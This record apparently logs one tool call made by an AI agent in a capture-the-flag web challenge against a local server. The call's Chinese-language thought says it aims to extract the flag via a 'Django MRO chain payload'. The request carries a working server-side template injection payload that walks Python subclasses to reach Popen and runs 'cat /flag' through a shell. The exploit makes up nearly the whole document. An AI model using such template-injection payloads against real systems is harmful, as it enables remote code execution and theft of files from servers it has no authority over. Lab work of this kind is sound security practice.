# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 使用Django MRO链payload读取环境变量或敏感文件提取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to file read payload if no flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Host: localhost:32816","method":"GET","query-params":"name={% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__ == 'Popen' %}{{ c('cat /flag',shell=True,stdout=-1).communicate() }}{% endif %}{% endfor %}","redirect-times":0,"regexp-match":"(?i)(flag\\{|b'flag)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32816/greet/"},"human_readable_thought":"使用Django MRO链payload读取环境变量或敏感文件提取flag","identifier":"ssti_django_mro_exploit"}
```

